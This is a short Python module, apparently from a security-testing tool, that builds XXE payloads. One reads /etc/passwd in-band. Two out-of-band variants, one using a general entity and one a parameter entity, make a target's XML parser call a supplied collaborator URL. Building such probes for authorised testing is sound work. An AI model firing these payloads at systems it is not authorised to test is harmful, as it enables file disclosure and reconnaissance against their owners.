"""XML External Entity (XXE) payloads.

Each declares an external entity and references it. In-band reads a local file whose
contents we can recognise; the OOB variants make the parser fetch our collaborator
(useful when the entity value isn't reflected). All are inert XML — no writes.
"""

from __future__ import annotations

_HEADER = '<?xml version="1.0" encoding="UTF-8"?>'


def inband_file_read() -> str:
    """Resolve file:///etc/passwd into the document body for direct reflection."""
    return (
        f"{_HEADER}"
        '<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        "<root>&xxe;</root>"
    )


def oob_external_entity(url: str) -> str:
    """Direct external entity pointing at the collaborator (general entity)."""
    return (
        f"{_HEADER}"
        f'<!DOCTYPE root [<!ENTITY xxe SYSTEM "{url}">]>'
        "<root>&xxe;</root>"
    )


def oob_parameter_entity(url: str) -> str:
    """Parameter-entity form — fires during DTD parsing even when general entities
    in the body are ignored."""
    return (
        f"{_HEADER}"
        f'<!DOCTYPE root [<!ENTITY % xxe SYSTEM "{url}"> %xxe;]>'
        "<root>probe</root>"
    )
